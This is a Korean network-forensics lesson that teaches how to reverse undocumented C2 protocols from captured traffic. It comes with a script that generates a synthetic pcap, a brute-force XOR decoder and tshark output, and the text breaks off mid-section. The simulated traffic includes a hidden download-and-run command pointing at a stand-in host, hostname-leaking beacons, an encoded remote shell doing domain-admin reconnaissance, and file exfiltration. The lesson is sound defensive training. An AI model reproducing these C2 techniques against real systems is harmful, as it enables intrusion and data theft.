---
title: "5.8강 — 문서화되지 않은 프로토콜 분석: 악성코드 없이 통신만으로 구조를 읽어 내기"
tags:
  - training
  - network-forensics
  - protocol-analysis
  - c2
  - suricata
  - wireshark-lua
---

# 5.8강 — 문서화되지 않은 프로토콜 분석: 악성코드 없이 통신만으로 구조를 읽어 내기 { #protocol-reversing }

!!! abstract "이번 회차의 범위"
    - **네트워크 프로토콜 리버싱**&#8203;이 무엇이고, 조사에서 노리는 두 가지 목표(추가 탐지 지표, 디코더)
    - 모르는 프로토콜에서 보는 다섯 가지: **구조, 흐름, 캡슐화, 기능, 인코딩·암호화**
    - 자료원 세 가지와 현실적인 목표: "전부 이해"가 아니라 "충분히 쓸 만한 만큼"
    - 실습: 한 PC에서 나온 네 가지 수상한 통신을 차례로 분석(직접 실행)
        - 정상 웹 페이지 안에 숨긴 명령, HTTP 헤더에 숨긴 데이터, HTTP 위의 XOR 바이너리, 순수 바이너리 프로토콜
    - 분석 결과를 **Wireshark Lua 디섹터**&#8203;와 **Suricata 서명**&#8203;으로 바꾸기

!!! note "실습 환경과 표기"
    사례 pcap(`case58.pcap`)은 이 페이지의 `mk58.py`가 만든 **훈련용 데이터**&#8203;예요. 진짜 악성코드는 없고, 내려받은 "실행 파일"도 앞부분만 PE 형식을 흉내 낸 무작위 바이트예요. 브라우저·curl·파이썬의 헤더 순서 비교(7.1절)는 실제 프로그램으로 보낸 요청을 받아 적은 거예요. 분석은 tshark 4.2.2(Lua 5.2), tcpflow, xxd, 파이썬 3.13, Suricata 7.0.3으로 했고, **(직접 실행 결과)**&#8203;는 2026-12-14(KST)에 얻었어요. 시각은 한국 시간이에요. 사례는 **(가상 사례)**&#8203;예요.

## 1. 상황: 첨부 파일을 연 뒤 { #situation }

**(가상 사례)** 2026-12-10(목) 오전, 사용자 구역 PC `WS-0644`(10.10.6.44, 사용자 jkim)에서 메일 첨부 파일을 열었다는 신고가 들어왔어요. 사용자는 "10시 10분쯤 열었는데 아무 일도 안 일어났다"고 해요. 사용자 구역 출구 센서의 10:05~10:45 pcap이 있고, PC는 이미 격리돼 악성코드 분석팀이 디스크를 보고 있어요. 하지만 결과는 며칠 뒤에나 나와요.

지금 당장 알고 싶은 건 이거예요.

1. 이 PC가 **무엇과, 어떤 방식으로** 통신했나?
2. 공격자가 **무엇을 했나**(명령, 가져간 것)?
3. **다른 PC**&#8203;에서 같은 통신을 찾으려면 무엇을 검색하나?

악성코드를 뜯어보지 않고 **통신만으로** 이 질문에 답하는 게 이번 회차의 주제예요.

## 2. 네트워크 프로토콜 리버싱이란 { #what-is-it }

**네트워크 프로토콜 리버싱**&#8203;은 명세(설명서) 없이 프로토콜의 **구조, 속성, 데이터**&#8203;를 뽑아내는 일이에요. 보통 프로토콜의 의미는 악성 실행 파일을 정적·동적으로 분석해서 알아내는데, 시간이 오래 걸리고 경우에 따라 필요 없기도 해요. 조사에서는 빨리, 최대한 많이 알아내서 다음 두 가지에 쓰려는 거예요.

- **추가 탐지 지표**: 다른 PC, 다른 시점의 같은 활동을 찾는 네트워크 지표(문자열, 길이, 순서, 시간 간격 등)
- **디코더**: 기록된 통신을 풀어서 **공격자가 실제로 무엇을 했는지** 보여 주는 도구

## 3. 무엇을 보나: 다섯 가지 속성 { #attributes }

| 속성 | 질문 | 예 |
| --- | --- | --- |
| 구조 | 제어 신호, 메타데이터, 실제 데이터가 각 메시지 안에 어떻게 배치되나? | 고정 문자열 + 길이 필드 + 압축 데이터 |
| 흐름 | 명령과 응답의 **시간, 순서, 크기, 방향**&#8203;은? | 60초마다 GET, 명령 뒤에 큰 업로드 |
| 캡슐화 | 무엇에 실려 가나? | ICMP, UDP, TCP, TLS, HTTP |
| 기능 | 공격자가 내릴 수 있는 명령은? | 파일 내려받기·올리기, 셸, 드라이브 목록 |
| 인코딩·암호화 | 데이터를 싣기 전에 어떻게 바꾸나? | Base64, XOR, 압축, AES. 주로 IDS 서명을 피하려고 |

이 표를 **빈칸 채우기**&#8203;처럼 쓰면 좋아요. 실습 끝(12절)에서 네 프로토콜에 대해 이 표를 채워요.

## 4. 자료원과 현실적인 목표 { #sources-and-goals }

자료원은 보통 셋이에요.

1. 감염된 PC의 **클라이언트** 실행 파일(또는 소스)
2. 공격자가 쓴 **서버** 프로그램(또는 소스)
3. **캡처한 네트워크 통신**

셋 다 있으면 가장 좋지만, 현실에서는 대개 클라이언트와 통신만 있어요. 이번 사례처럼 클라이언트 분석 결과가 늦게 나오면 **통신만** 갖고 시작해요.

목표도 현실적으로 잡아야 해요. 요즘 프로토콜은 복잡해서 전부 이해하려면 시간이 끝없이 들어요. 하지만 **충분히 많은 트래픽에 늘 나타나는 고유한 문자열 하나**&#8203;만 찾아도 지표로는 충분하고, 파일 올리기·내리기 같은 **기능**&#8203;만 알아도 피해 범위를 잡는 데 큰 도움이 돼요.

!!! warning "포렌식 습관과 부딪히는 부분"
    디지털 포렌식은 "확인된 사실만 말하기"에 익숙하지만, 프로토콜 리버싱은 **가설을 세우고 고쳐 가는** 작업이에요. 그래서 문서에 **관찰(본 것)과 가설(추정한 것)을 구분**&#8203;해 적고, 가설에는 근거와 확신 정도를 붙여요. 나중에 악성코드 분석 결과로 확인되거나 뒤집혀도 추적할 수 있게요.

## 5. 실습 준비: 전체 그림부터 { #lab-overview }

??? example "mk58.py — 사례 pcap 생성 스크립트(훈련용, 결정적)"
    ```python
    """Lesson 5.8 dataset: case58.pcap (deterministic, seed 58).
    A user PC (WS-0644, 10.10.6.44) talks to three unknown protocols after opening an
    attachment on 2026-12-10 (KST). Every byte here is made up for training; nothing
    in it is real malware."""
    import base64, random, struct, zlib, sys, datetime
    sys.path.insert(0, __file__.rsplit('/', 1)[0])
    from pcapw import Pcap, Session

    random.seed(58)
    KST = datetime.timezone(datetime.timedelta(hours=9))
    def T(hms):
        h, m, s = hms.split(':')
        return datetime.datetime(2026, 12, 10, int(h), int(m), 0, tzinfo=KST).timestamp() + float(s)

    GW = '00:1c:42:fe:00:01'
    PC = ('00:1c:42:6a:06:44', '10.10.6.44', None, 128)
    def cli(port): return (PC[0], PC[1], port, PC[3])
    def srv(ip, port, ttl=50): return (GW, ip, port, ttl)
    eph = iter(range(51120, 60000, 7))

    pc = Pcap(sys.argv[1] if len(sys.argv) > 1 else 'case58.pcap')
    CRLF = '\r\n'
    def http(lines, body=b''):
        return (CRLF.join(lines) + CRLF + CRLF).encode() + body

    CHROME_UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                 '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')

    # --- normal browsing: intranet portal (browser header order) ---
    def browse(t, path):
        s = Session(pc, T(t), cli(next(eph)), srv('10.10.1.80', 80, 63))
        s.send(True, http([f'GET {path} HTTP/1.1', 'Host: intranet.corp.example', 'Connection: keep-alive',
            'Upgrade-Insecure-Requests: 1', 'User-Agent: ' + CHROME_UA,
            'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
            'Referer: http://intranet.corp.example/', 'Accept-Encoding: gzip, deflate',
            'Accept-Language: ko-KR,ko;q=0.9,en-US;q=0.8', 'Cookie: PORTALSESSION=7f3a91c2e0b4']))
        body = b'<!DOCTYPE html>\n<html><head><title>Intranet</title></head><body>' + b'x' * 900 + b'</body></html>\n'
        s.send(False, http(['HTTP/1.1 200 OK', 'Server: nginx', 'Content-Type: text/html; charset=utf-8',
                            f'Content-Length: {len(body)}'], body))
        s.close()
    for t, p in [('10:05:11', '/'), ('10:05:40', '/notice/2026-1209'), ('10:21:02', '/hr/leave'), ('10:44:30', '/')]:
        browse(t, p)

    # --- protocol A: commands hidden in a compromised web page ---
    def enc_a(cmd, key):
        return base64.b64encode(bytes(b ^ key for b in cmd.encode())).decode()
    A_CMDS = [('10:12:31', 71, 'dl|http://www.harbour-cafe.example/img/banner-0412.gif|svcupd.exe'),
              ('10:22:33', 133, 'nop|600'),
              ('10:32:30', 206, 'nop|600')]
    page = (b'<!DOCTYPE html>\n<html lang="en">\n<head><meta charset="utf-8"><title>Harbour Cafe - News</title></head>\n'
            b'<body>\n<h1>News</h1>\n<ul>\n' + b''.join(
            b'<li><a href="/news/view.php?id=%d">Weekly specials %d</a></li>\n' % (i, i) for i in range(40, 20, -1)) +
            b'</ul>\n</body>\n</html>\n')
    for t, key, cmd in A_CMDS:
        s = Session(pc, T(t), cli(next(eph)), srv('203.0.113.45', 80))
        s.send(True, http(['GET /news/list.php?p=2 HTTP/1.1',
            'User-Agent: Mozilla/5.0 (Windows NT 10.0; WS-0644; 10.10.6.44)',
            'Host: www.harbour-cafe.example', 'Cache-Control: no-cache']))
        body = f'<!--rv:{enc_a(cmd, key)}({key})-->\n'.encode() + page
        s.send(False, http(['HTTP/1.1 200 OK', datetime.datetime.fromtimestamp(T(t), datetime.timezone.utc).strftime('Date: %a, %d %b %Y %H:%M:%S GMT'), 'Server: Apache/2.4.29 (Ubuntu)',
            'X-Powered-By: PHP/7.2.24', 'Content-Type: text/html; charset=UTF-8', f'Content-Length: {len(body)}'], body))
        s.close()
        if cmd.startswith('dl|'):
            stub = (b'MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00' + b'\x00' * 44 + b'\x80\x00\x00\x00' +
                    b'\x0e\x1f\xba\x0e\x00\xb4\x09\xcd\x21\xb8\x01\x4c\xcd\x21This program cannot be run in DOS mode.\r\r\n$' +
                    b'\x00' * 7)
            stub = stub.ljust(0x80, b'\x00') + b'PE\x00\x00\x64\x86' + b'\x00' * 18
            exe = stub + bytes(random.getrandbits(8) for _ in range(18432 - len(stub)))
            s = Session(pc, T(t) + 1.2, cli(next(eph)), srv('203.0.113.45', 80))
            s.send(True, http(['GET /img/banner-0412.gif HTTP/1.1',
                'User-Agent: Mozilla/5.0 (Windows NT 10.0; WS-0644; 10.10.6.44)',
                'Host: www.harbour-cafe.example', 'Cache-Control: no-cache']))
            s.send(False, http(['HTTP/1.1 200 OK', 'Server: Apache/2.4.29 (Ubuntu)', 'Content-Type: image/gif',
                                f'Content-Length: {len(exe)}'], exe))
            s.close()

    # --- protocol B: backdoor polling with data in the Cookie header ---
    def b64(s): return base64.b64encode(s.encode()).decode()
    t = T('10:14:05')
    for i in range(17):
        msg = 'act=hello;cid=4817;host=WS-0644;user=jkim;ver=2.3;' if i == 0 else 'act=poll;cid=4817;'
        s = Session(pc, t, cli(next(eph)), srv('198.51.100.77', 8080))
        s.send(True, http(['GET /index.html HTTP/1.1', 'Cookie: ' + b64(msg), 'Host: 198.51.100.77:8080',
                           'User-Agent: ' + CHROME_UA, 'Accept: */*', 'Connection: Keep-Alive']))
        hdr = ['HTTP/1.1 200 OK', 'Server: Microsoft-IIS/10.0', 'Content-Type: text/html', 'Content-Length: 0']
        if i == 16:
            hdr.insert(3, 'Set-Cookie: t=' + b64('do=shell;to=/search48213;key=a7;'))
        s.send(False, http(hdr))
        s.close()
        t += 60 + random.uniform(-2.5, 2.5)

    # --- protocol C: XOR-encoded shell over HTTP POST ---
    KEY = 0xa7
    def xor_pad(text):
        raw = text.encode()
        raw += b'\x00' * (-len(raw) % 16)
        return bytes(b ^ KEY for b in raw)
    PROMPT = 'C:\\Users\\jkim\\AppData\\Local\\Temp>'
    convo = [
        ('Microsoft Windows [Version 10.0.19045.5247]\r\n(c) Microsoft Corporation. All rights reserved.\r\n\r\n' + PROMPT,
         'whoami\r\n'),
        ('whoami\r\ncorp\\jkim\r\n\r\n' + PROMPT, 'net group "Domain Admins" /domain\r\n'),
        ('net group "Domain Admins" /domain\r\nThe request will be processed at a domain controller for domain corp.example.\r\n\r\n'
         'Group name     Domain Admins\r\nComment        Designated administrators of the domain\r\n\r\nMembers\r\n\r\n'
         '-------------------------------------------------------------------------------\r\n'
         'Administrator            adm-yhan                 svc-backup\r\nThe command completed successfully.\r\n\r\n' + PROMPT,
         'exit\r\n'),
    ]
    t = T('10:31:02')
    for i, (up, down) in enumerate(convo):
        body = xor_pad(up)
        s = Session(pc, t, cli(next(eph)), srv('198.51.100.77', 8080))
        s.send(True, http(['POST /search48213?h1=DEDIDBDH HTTP/1.1', 'User-Agent: Mozilla/5.0 (compatible;Windows NT 10.0)',
                           'Host: 198.51.100.77:8080', f'Content-Length: {len(body)}', 'Connection: Keep-Alive',
                           'Cache-Control: no-cache'], body))
        rb = xor_pad(down)
        s.send(False, http(['HTTP/1.1 200 OK', 'Server: Microsoft-IIS/10.0', 'Content-Type: text/html',
                            f'Content-Length: {len(rb)}'], rb))
        s.close()
        t += 6 + i * 3.1

    # --- protocol D: custom binary protocol on TCP 443 (not TLS) ---
    MAGIC = b'Lumen'
    def frame(raw):
        z = zlib.compress(raw, 9)
        return MAGIC + struct.pack('<II', len(MAGIC) + 8 + len(z), len(raw)) + z
    def pad(s, n): return s.encode().ljust(n, b'\x00')
    login = (bytes([0x66]) + struct.pack('<IBI', 2496, 1, 19045) + pad('WS-0644', 32) +
             pad('Windows 10 Enterprise 22H2', 64) + pad('jkim', 32) + pad('Intel(R) Core(TM) i5-10500 CPU', 48))
    doc = ('Quarterly budget review 2027 (draft)\n' + ''.join(
        f'{random.choice(["Ops","Sales","R&D","HR","IT"])},{random.randint(1000,99999)},{random.randint(1,12)}\n' for _ in range(900))).encode()
    msgs = [
        (True, 0.0, login),
        (False, 0.4, bytes([0x01]) + struct.pack('<I', 30)),
        (True, 30.0, bytes([0x0f])),
        (False, 31.0, bytes([0x20])),
        (True, 31.3, bytes([0x21]) + 'C:\\|D:\\|\\\\fs01\\projects'.encode('utf-16-le')),
        (False, 44.0, bytes([0x30]) + 'D:\\Finance\\budget-2027-draft.csv'.encode('utf-16-le')),
        (True, 44.5, bytes([0x31]) + struct.pack('<I', len(doc)) + doc),
        (True, 75.0, bytes([0x0f])),
        (True, 105.0, bytes([0x0f])),
    ]
    s = Session(pc, T('10:40:12'), cli(next(eph)), srv('192.0.2.150', 443, 47))
    base = s.t
    for from_c, at, raw in msgs:
        s.t = max(s.t, base + at)
        s.send(from_c, frame(raw))
    s.close()
    pc.close()
    ```

??? example "pcapw.py — 간단한 pcap 작성기"
    ```python
    """Minimal pcap writer: Ethernet/IPv4/TCP sessions with handshake, data and FIN."""
    import struct

    def csum(b):
        if len(b) % 2: b += b'\0'
        s = sum(struct.unpack('!%dH' % (len(b)//2), b))
        while s >> 16: s = (s & 0xffff) + (s >> 16)
        return (~s) & 0xffff

    def ip2b(ip): return bytes(int(x) for x in ip.split('.'))

    class Pcap:
        def __init__(self, path):
            self.f = open(path, 'wb')
            self.f.write(struct.pack('<IHHiIII', 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1))
            self.ipid = 0x1200
        def pkt(self, t, smac, dmac, sip, dip, sp, dp, seq, ack, flags, data=b'', ttl=128):
            tcp = struct.pack('!HHIIBBHHH', sp, dp, seq & 0xffffffff, ack & 0xffffffff, 5 << 4, flags, 64240, 0, 0) + data
            ph = ip2b(sip) + ip2b(dip) + struct.pack('!BBH', 0, 6, len(tcp))
            c = csum(ph + tcp)
            tcp = tcp[:16] + struct.pack('!H', c) + tcp[18:]
            self.ipid += 1
            iph = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(tcp), self.ipid & 0xffff, 0x4000, ttl, 6, 0, ip2b(sip), ip2b(dip))
            iph = iph[:10] + struct.pack('!H', csum(iph)) + iph[12:]
            fr = bytes.fromhex(dmac.replace(':', '')) + bytes.fromhex(smac.replace(':', '')) + b'\x08\x00' + iph + tcp
            sec = int(t); us = int(round((t - sec) * 1e6))
            self.f.write(struct.pack('<IIII', sec, us, len(fr), len(fr)) + fr)
        def close(self): self.f.close()

    class Session:
        """TCP session between client c=(mac,ip,port,ttl) and server s=(mac,ip,port,ttl)."""
        def __init__(self, pc, t, c, s, rtt=0.03):
            self.p, self.t, self.c, self.s, self.rtt = pc, t, c, s, rtt
            self.cs, self.ss = 100000 + (hash((c[2], s[2])) % 900000) * 1000, 300000000 + c[2] * 7
            self._raw(c, s, self.cs, 0, 0x02); self.cs += 1; self.t += rtt / 2
            self._raw(s, c, self.ss, self.cs, 0x12); self.ss += 1; self.t += rtt / 2
            self._raw(c, s, self.cs, self.ss, 0x10); self.t += 0.001
        def _raw(self, a, b, seq, ack, fl, data=b''):
            self.p.pkt(self.t, a[0], b[0], a[1], b[1], a[2], b[2], seq, ack, fl, data, ttl=a[3])
        def send(self, from_client, data, gap=0.001, mss=1400):
            a, b = (self.c, self.s) if from_client else (self.s, self.c)
            for i in range(0, len(data), mss):
                chunk = data[i:i + mss]
                if from_client:
                    self._raw(a, b, self.cs, self.ss, 0x18, chunk); self.cs += len(chunk)
                else:
                    self._raw(a, b, self.ss, self.cs, 0x18, chunk); self.ss += len(chunk)
                self.t += gap
            self.t += self.rtt / 2
            if from_client: self._raw(b, a, self.ss, self.cs, 0x10)
            else: self._raw(b, a, self.cs, self.ss, 0x10)
            self.t += 0.001
        def wait(self, sec): self.t += sec
        def close(self):
            self._raw(self.c, self.s, self.cs, self.ss, 0x11); self.cs += 1; self.t += self.rtt / 2
            self._raw(self.s, self.c, self.ss, self.cs, 0x11); self.ss += 1; self.t += self.rtt / 2
            self._raw(self.c, self.s, self.cs, self.ss, 0x10)
            return self.t
    ```

먼저 HTTP 요청을 시간순으로 봐요.

**(직접 실행 결과)**

```text
$ tshark -r case58.pcap -t ad -Y http.request -T fields -e _ws.col.Time -e ip.dst -e tcp.dstport -e http.request.method -e http.request.uri | cut -c12-
10:05:11.031000	10.10.1.80	80	GET	/
10:05:40.031000	10.10.1.80	80	GET	/notice/2026-1209
10:12:31.031000	203.0.113.45	80	GET	/news/list.php?p=2
10:12:32.231000	203.0.113.45	80	GET	/img/banner-0412.gif
10:14:05.031000	198.51.100.77	8080	GET	/index.html
10:15:05.258083	198.51.100.77	8080	GET	/index.html
10:16:06.959292	198.51.100.77	8080	GET	/index.html
10:17:08.418865	198.51.100.77	8080	GET	/index.html
10:18:09.708913	198.51.100.77	8080	GET	/index.html
10:19:09.635710	198.51.100.77	8080	GET	/index.html
10:20:11.409986	198.51.100.77	8080	GET	/index.html
10:21:02.031000	10.10.1.80	80	GET	/hr/leave
10:21:10.512370	198.51.100.77	8080	GET	/index.html
10:22:11.620780	198.51.100.77	8080	GET	/index.html
10:22:33.031000	203.0.113.45	80	GET	/news/list.php?p=2
10:23:10.555883	198.51.100.77	8080	GET	/index.html
10:24:12.603317	198.51.100.77	8080	GET	/index.html
10:25:11.811491	198.51.100.77	8080	GET	/index.html
10:26:10.693907	198.51.100.77	8080	GET	/index.html
10:27:08.819111	198.51.100.77	8080	GET	/index.html
10:28:07.958396	198.51.100.77	8080	GET	/index.html
10:29:09.670727	198.51.100.77	8080	GET	/index.html
10:30:07.274097	198.51.100.77	8080	GET	/index.html
10:31:02.031000	198.51.100.77	8080	POST	/search48213?h1=DEDIDBDH
10:31:08.031000	198.51.100.77	8080	POST	/search48213?h1=DEDIDBDH
10:31:17.131000	198.51.100.77	8080	POST	/search48213?h1=DEDIDBDH
10:32:30.031000	203.0.113.45	80	GET	/news/list.php?p=2
10:44:30.031000	10.10.1.80	80	GET	/
```

인트라넷(10.10.1.80) 말고 바깥으로 나간 HTTP가 세 갈래예요. `203.0.113.45`로 약 10분마다, `198.51.100.77:8080`으로 약 1분마다, 10:31에는 같은 서버로 POST 세 번이에요. HTTP가 아닌 연결도 하나 있는데(9절), 먼저 User-Agent부터 세어 봐요.

**(직접 실행 결과)**

```text
$ tshark -r case58.pcap -Y 'http.request && ip.dst!=10.10.1.80' -T fields -e http.user_agent | sort | uniq -c
      4 Mozilla/5.0 (Windows NT 10.0; WS-0644; 10.10.6.44)
     17 Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
      3 Mozilla/5.0 (compatible;Windows NT 10.0)
```

세 가지 모두 이상해요. 첫째는 괄호 안에 **호스트 이름과 IP 주소**&#8203;가 들어 있어요. 둘째는 평범한 Chrome처럼 보이지만 Chrome은 `Accept: */*`로 문서를 1분마다 받지 않아요(7절). 셋째는 `compatible;` 뒤에 **공백이 없어요.** 흔한 User-Agent는 괄호 안 세미콜론 뒤에 공백을 둬요. 그 자체가 악성의 증거는 아니지만 더 볼 이유가 돼요.

## 6. 프로토콜 A: 정상 웹 페이지에 숨긴 명령 { #protocol-a }

공격자는 **정상 웹사이트**&#8203;를 뚫어 명령이나 파일을 올려 두는 일이 많아요. 남의 서버 자원을 쓰고, 자기 위치도 숨길 수 있어서예요. 정상 사이트라서 내용이 많으니, HTTP와 HTML을 잘 알아야 이상한 부분이 보여요.

첫 요청과 응답을 봐요.

**(직접 실행 결과)**

```text
$ tshark -r case58.pcap -q -z follow,tcp,ascii,2 | sed -n '7,30p'
156
GET /news/list.php?p=2 HTTP/1.1
User-Agent: Mozilla/5.0 (Windows NT 10.0; WS-0644; 10.10.6.44)
Host: www.harbour-cafe.example
Cache-Control: no-cache


	1400
HTTP/1.1 200 OK
Date: Thu, 10 Dec 2026 01:12:31 GMT
Server: Apache/2.4.29 (Ubuntu)
X-Powered-By: PHP/7.2.24
Content-Type: text/html; charset=UTF-8
Content-Length: 1514

<!--rv:Iys7LzMzN31oaDAwMGkvJjUlKDI1aiQmISJpIj8mKjcrImguKiBoJSYpKSI1andzdnVpIC4hOzQxJDI3I2kiPyI=(71)-->
<!DOCTYPE html>
<html lang="en">
<head><meta charset="utf-8"><title>Harbour Cafe - News</title></head>
<body>
<h1>News</h1>
<ul>
<li><a href="/news/view.php?id=40">Weekly specials 40</a></li>
<li><a href="/news/view.php?id=39">Weekly specials 39</a></li>
```

- 요청 User-Agent에 `WS-0644; 10.10.6.44`. 공격자가 서버 로그에서 **어느 PC가 접속했는지** 구별하려고 흔히 넣는 정보예요. 이렇게 그대로 넣기도 하고 인코딩하기도 해요.
- 응답은 Apache·PHP가 동적으로 만든 페이지예요. 그런데 `<!DOCTYPE html>` **앞**&#8203;에 `<!--rv:...(71)-->`라는 주석이 있어요. 정상 HTML이라면 이 자리에 뭔가를 둘 이유가 거의 없고, 안의 내용은 Base64처럼 생겼어요.

같은 페이지를 세 번 받았으니 세 주석을 비교해요. 모두 `<!--rv:<Base64>(<정수>)-->` 꼴이고 정수가 매번 달라요(71, 133, 206). **정수가 키**&#8203;일 수 있다는 가설을 세우고, Base64를 푼 뒤 한 바이트 XOR 키 256개를 모두 대입해 봐요.

??? example "brute58.py — Base64 해독 후 한 바이트 XOR 전수 대입"
    ```python
    """Find <!--rv:...(N)--> comments in hex HTTP bodies (stdin), base64-decode,
    then try every single-byte XOR key. Score = share of bytes that look like a URL or a
    command (lowercase letters, digits, | : / . _ -); "printable" alone is not enough,
    because XOR with a printable key often leaves text printable."""
    import base64, re, sys, string
    ok = set(b'abcdefghijklmnopqrstuvwxyz0123456789|:/._-')
    for line in sys.stdin:
        body = bytes.fromhex(line.split()[-1])
        m = re.match(rb'<!--rv:([A-Za-z0-9+/=]+)\((\d+)\)-->', body)
        if not m: continue
        blob, n = base64.b64decode(m.group(1)), int(m.group(2))
        score = lambda k: sum(((b ^ k) in ok) for b in blob) / len(blob)
        top = max(score(k) for k in range(256))
        cands = [k for k in range(256) if score(k) == top]
        print(f'int={n:<3} len={len(blob):<3} best score={top:.0%} candidate keys={len(cands)}')
        for k in cands[:4] + ([n] if n in cands[4:] else []):
            mark = '  <- same as int' if k == n else ''
            print(f'    key={k:<3} (0x{k:02x})  {bytes(b ^ k for b in blob).decode("latin-1")}{mark}')
    ```

**(직접 실행 결과)**

```text
$ tshark -r case58.pcap -Y 'ip.src==203.0.113.45 && http.response' -T fields -e http.file_data | python3 scripts/brute58.py
int=71  len=65  best score=100% candidate keys=1
    key=71  (0x47)  dl|http://www.harbour-cafe.example/img/banner-0412.gif|svcupd.exe  <- same as int
int=133 len=7   best score=100% candidate keys=4
    key=128 (0x80)  kjuy355
    key=129 (0x81)  jktx244
    key=131 (0x83)  hivz066
    key=133 (0x85)  nop|600  <- same as int
int=206 len=7   best score=100% candidate keys=4
    key=200 (0xc8)  hivz066
    key=202 (0xca)  jktx244
    key=203 (0xcb)  kjuy355
    key=206 (0xce)  nop|600  <- same as int
```

- 긴 첫 메시지는 후보 키가 **딱 하나(71)**&#8203;이고, 괄호 안 정수와 같아요. 내용은 `dl|URL|파일 이름`, 즉 "내려받아라" 명령이에요.
- 짧은 두 메시지(7바이트)는 그럴듯한 후보가 네 개씩 나와요. **짧은 데이터는 전수 대입만으로 답이 하나로 안 정해져요.** 첫 메시지에서 얻은 규칙(정수 = 키)을 적용하면 둘 다 `nop|600`("600초 동안 할 일 없음")이 돼요. 규칙 하나가 세 메시지를 모두 설명하니 가설의 확신이 높아져요.
- 점수 기준도 조심해요. "출력 가능한 문자 비율"만 보면 키 0을 포함한 많은 키가 100%가 나왔어요. 출력 가능한 키로 XOR하면 글자가 글자로 바뀌는 경우가 많기 때문이에요. 그래서 URL·명령에 나올 만한 문자(소문자, 숫자, `|:/._-`)로 점수를 매겼어요.

명령이 가리킨 파일도 내려받았는지 확인해요.

**(직접 실행 결과)**

```text
$ rm -rf objs; tshark -r case58.pcap -q --export-objects http,objs; file objs/banner-0412.gif; xxd -l 96 objs/banner-0412.gif; tshark -r case58.pcap -Y 'http.content_type contains "image"' -T fields -e http.content_type -e http.content_length
objs/banner-0412.gif: PE Unknown PE signature 0x3294 (Unknown subsystem 0xffffd443) x86-64, for MS Windows
00000000: 4d5a 9000 0300 0000 0400 0000 ffff 0000  MZ..............
00000010: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000020: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000030: 0000 0000 0000 0000 0000 0000 8000 0000  ................
00000040: 0e1f ba0e 00b4 09cd 21b8 014c cd21 5468  ........!..L.!Th
00000050: 6973 2070 726f 6772 616d 2063 616e 6e6f  is program canno
image/gif	18432
```

이름(`.gif`)과 Content-Type(`image/gif`)은 그림인데, 내용은 `MZ`로 시작하고 "This program cannot be run in DOS mode"가 보이는 **Windows 실행 파일 형식**&#8203;이에요(이 훈련 데이터에서는 앞부분만 흉내 낸 가짜예요). 명령을 받은 지 1.2초 만에 내려받았어요.

**지금까지의 관찰과 가설**

- 관찰: 첫 단계 프로그램은 User-Agent에 호스트 이름과 IP를 넣어 약 10분마다 정상 사이트의 같은 페이지를 받아요.
- 관찰: 응답 맨 앞의 `<!--rv:...(N)-->`는 Base64 + 한 바이트 XOR(키 = N)이에요.
- 가설(높음): 프로그램은 이 주석을 읽어 `dl`(내려받아 실행)과 `nop`(대기) 명령을 수행해요. 실행했는지는 통신만으로는 모르지만, 약 1분 반 뒤(10:14:05) 새 통신(7절)이 시작된 것이 정황이에요.

이런 구조는 실제로도 오래전부터 쓰였어요. 2013년 공개된 Mandiant의 APT1 보고서는 정상처럼 보이는 웹 페이지의 특정 태그 속성에 인코딩된 URL을 숨기고, 함께 있는 정수를 복호화 인덱스로 쓰는 WEBC2 계열 백도어를 설명해요.

## 7. 프로토콜 B: HTTP 헤더에 숨긴 데이터 { #protocol-b }

악성코드는 자기만의 프로토콜을 만들기도 하지만, **기존 라이브러리와 흔한 프로토콜**&#8203;을 쓰는 경우가 훨씬 많아요. HTTP의 URL, 쿠키, 다른 헤더에 정보를 넣으면 **눈에 잘 띄는 곳에 숨을 수** 있고, 웹 프록시도 통과하기 쉬워요. 바이너리 프로토콜로는 어려운 일이에요.

### 7.1 헤더 순서로 프로그램 알아보기 { #header-order }

HTTP 명세는 헤더의 순서를 정하지 않지만, **프로그램마다 순서가 거의 고정**&#8203;돼 있어요. 같은 요청을 Chromium, curl, 파이썬으로 보내 받은 그대로 적었어요.

**(직접 실행 결과)**

```text
$ tr -d '\r' < hdr58.raw
GET /news/list.php?p=2 HTTP/1.1
Host: 127.0.0.1:18080
Connection: keep-alive
sec-ch-ua: "Chromium";v="158", "Not.A/Brand";v="24", "HeadlessChrome";v="158"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/158.0.8127.88 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br, zstd
Cookie: sid=abc123

GET /news/list.php?p=2 HTTP/1.1
Host: 127.0.0.1:18080
User-Agent: curl/8.5.0
Accept: */*
Cookie: sid=abc123

GET /news/list.php?p=2 HTTP/1.1
Accept-Encoding: identity
Host: 127.0.0.1:18080
User-Agent: Python-urllib/3.13
Cookie: sid=abc123
Connection: close
```

세 프로그램 모두 `Host`가 앞쪽이고 `Cookie`는 **맨 끝 또는 끝 가까이**&#8203;예요. 이제 1분마다 나간 요청을 봐요.

**(직접 실행 결과)**

```text
$ tshark -r case58.pcap -q -z follow,tcp,ascii,4 | sed -n '7,14p'
294
GET /index.html HTTP/1.1
Cookie: YWN0PWhlbGxvO2NpZD00ODE3O2hvc3Q9V1MtMDY0NDt1c2VyPWpraW07dmVyPTIuMzs=
Host: 198.51.100.77:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
Connection: Keep-Alive

$ tshark -r case58.pcap -Y 'http.cookie && ip.dst==198.51.100.77' -T fields -e http.cookie | sort | uniq -c
